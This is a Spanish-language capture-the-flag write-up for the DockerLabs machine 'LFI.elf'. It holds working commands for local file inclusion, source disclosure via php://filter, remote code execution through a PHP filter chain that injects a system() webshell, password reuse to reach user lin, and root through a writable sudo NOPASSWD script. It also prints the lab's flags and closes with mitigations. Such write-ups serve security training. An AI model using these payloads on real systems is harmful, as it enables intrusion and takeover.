# LFI.elf — DockerLabs | Writeup

> Máquina **LFI.elf** de [DockerLabs](https://dockerlabs.es/).
> Cadena completa: **LFI → divulgación de código con `php://filter` → RCE por *PHP Filter Chains* → `www-data` → `lin` → `root`**.

| | |
|---|---|
| **Plataforma** | DockerLabs |
| **Máquina** | LFI.elf |
| **Dificultad** | Media |
| **Atacante (Kali)** | `172.17.0.1` |
| **Víctima (contenedor)** | `172.17.0.2` |

---

## 1. Reconocimiento

Escaneo de todos los puertos con detección de servicios:

```bash
nmap -p- -sV --open -T4 172.17.0.2
```

Solo hay un puerto abierto: **80/tcp — Apache httpd 2.4.58 (Ubuntu)**. SSH cerrado.

---

## 2. Enumeración web y LFI

La aplicación es un "CTF LFI.elf". La página principal incluye otras mediante el parámetro `search`:

```
http://172.17.0.2/index.php?search=<fichero>
```

Leyendo el código fuente de `index.php` con el wrapper `php://filter` (divulgación de código fuente en base64):

```bash
curl -s "http://172.17.0.2/index.php?search=php://filter/convert.base64-encode/resource=index.php" \
  | grep -oE "[A-Za-z0-9+/=]{80,}" | base64 -d
```

El código confirma el **Local File Inclusion** sin sanitizar:

```php
if (isset($_GET['search'])) {
    $page = $_GET['search'];
    // Código vulnerable a LFI
    include($page);
} else {
    include("pages/home.php");
}
```

---

## 3. Lectura de credenciales

Con el LFI (ejecutando comandos tras conseguir RCE, ver siguiente paso) se localiza un directorio oculto `.secret_www-data` y un `secret.txt` en el webroot.

- `/var/www/html/secret.txt` — un mensaje dirigido a *"agent lin"*.
- `/var/www/.secret_www-data/.passwd/passwords.txt` → **`lin:agentelinsecreto`**
- `/var/www/.secret_www-data/agenda.txt` → **señuelo** (parece un diccionario de palabras, pero no se usa).

---

## 4. RCE — PHP Filter Chains

`allow_url_include` está **desactivado**, por lo que `data://` y `php://input` no permiten ejecución. Se consigue **RCE** encadenando filtros PHP (*PHP Filter Chains*) para inyectar código PHP arbitrario a través del `include`.

Se genera la cadena con [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) de Synacktiv, inyectando un webshell mínimo que ejecuta `$_GET['cmd']`:

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]);die(); ?>' \
  | grep '^php://filter' > chain.txt
```

Y se ejecutan comandos pasando la cadena en `search` y el comando en `cmd`:

```bash
CHAIN=$(cat chain.txt)
curl -s -G "http://172.17.0.2/index.php" \
  --data-urlencode "search=$CHAIN" \
  --data-urlencode "cmd=id; whoami; hostname"
```

Obtenemos ejecución como **`www-data`**:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
446a4126e498
```

![RCE www-data](assets/03-rce-www-data.png)

---

## 5. Escalada de privilegios: `www-data` → `lin`

En `/etc/passwd` existe el usuario **`lin`** (`uid=1001`, shell `/bin/bash`).

El `agenda.txt` es un **señuelo** (sus palabras no sirven como contraseña). La credencial válida es la de `passwords.txt`: la contraseña **`agentelinsecreto`** funciona directamente para `su lin`.

Como `su` requiere una TTY, se automatiza con un pequeño script Python usando `pty`:

```python
import pty, os, select, time
pid, fd = pty.fork()
if pid == 0:
    os.execvp("su", ["su", "lin", "-c", "id"])
# ... al detectar "Password:" se envía: agentelinsecreto
```

Resultado — somos **`lin`**:

```
uid=1001(lin) gid=1001(lin) groups=1001(lin),100(users)
```

![su lin](assets/05-lin-password-ok.png)

### Flag de usuario

```bash
cat /home/lin/user.txt
```

```
ed87c5c288f4909dde74cd499acbce92
```

![Flag usuario](assets/06-flag-usuario-lin.png)

---

## 6. Escalada de privilegios: `lin` → `root`

Revisando los permisos `sudo` de `lin`:

```bash
sudo -l
```

```
User lin may run the following commands on 446a4126e498:
    (ALL) NOPASSWD: /tmp/script.sh
```

`lin` puede ejecutar **`/tmp/script.sh` como root sin contraseña**, y `/tmp` es **escribible** por cualquiera. Basta con crear ese script con el contenido que queramos y ejecutarlo con `sudo`.

Explotación:

```bash
printf '#!/bin/bash\nid\ncat /root/root.txt\n' > /tmp/script.sh
chmod +x /tmp/script.sh
sudo /tmp/script.sh
```

Ejecución como **root**:

```
uid=0(root) gid=0(root) groups=0(root)
```

### Flag de root

```
2d264e1f92a8230d442750d69fba4cc5
```

![Root flag](assets/07-root-flag.png)

---

## Resumen de la cadena de ataque

1. **Reconocimiento** → único servicio: Apache 2.4.58 (puerto 80).
2. **LFI** en `index.php?search=` (`include($_GET['search'])` sin sanitizar).
3. **Divulgación de código** con `php://filter` → se localizan credenciales.
4. **RCE** por *PHP Filter Chains* (`allow_url_include` off) → shell como `www-data`.
5. **`www-data` → `lin`** reutilizando la contraseña `agentelinsecreto` (`agenda.txt` = señuelo).
6. **`lin` → `root`** abusando de `sudo NOPASSWD` sobre un script en `/tmp` (escribible).

## Flags

| Flag | Valor |
|------|-------|
| **Usuario** (`lin`) | `ed87c5c288f4909dde74cd499acbce92` |
| **Root** | `2d264e1f92a8230d442750d69fba4cc5` |

---

## Mitigaciones

- **No incluir entrada del usuario** en `include()`/`require()`. Usar una lista blanca de páginas permitidas.
- Deshabilitar wrappers peligrosos y validar/escapar rigurosamente cualquier parámetro que llegue a funciones de inclusión.
- **No guardar credenciales en el webroot** ni en ficheros accesibles por `www-data`.
- Evitar reutilizar contraseñas entre ficheros de "pistas" y cuentas reales.
- **`sudo` con `NOPASSWD` sobre scripts en rutas escribibles (`/tmp`) es crítico**: el binario/script debe ser propiedad de root, no modificable por el usuario y estar fuera de directorios world-writable.
